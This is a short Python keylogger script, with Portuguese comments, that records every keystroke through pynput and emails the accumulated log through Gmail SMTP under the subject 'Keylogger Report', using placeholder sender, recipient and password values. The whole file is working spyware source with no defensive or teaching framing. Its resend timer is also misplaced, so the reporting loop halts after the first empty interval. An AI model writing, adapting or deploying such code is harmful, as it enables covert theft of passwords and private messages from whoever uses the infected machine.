from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
log = ""
#CONFIGURAÇÃO DE EMAIL
EMAIL_ORIGIN = 'sender@example.com'
EMAIL_DESTINATION = 'recipient@example.com'
EMAIL_PASSWORD = 'yourpassword'

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Keylogger Report'
        msg['From'] = EMAIL_ORIGIN
        msg['To'] = EMAIL_DESTINATION

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGIN, EMAIL_PASSWORD)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar email: {e}") 


        log = ""


        Timer(60, enviar_email).start()  # Envia o email a cada 60 segundos



def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += ' '
        elif key == keyboard.Key.enter:
            log += '\n' 
        elif key == keyboard.Key.backspace:
            log += '[<]'       
        else:
            pass # Ignora outras teclas especiais


with keyboard.Listener(on_press=on_press) as listener:
    log = ""
    enviar_email()  # Inicia o envio de email
    listener.join()           
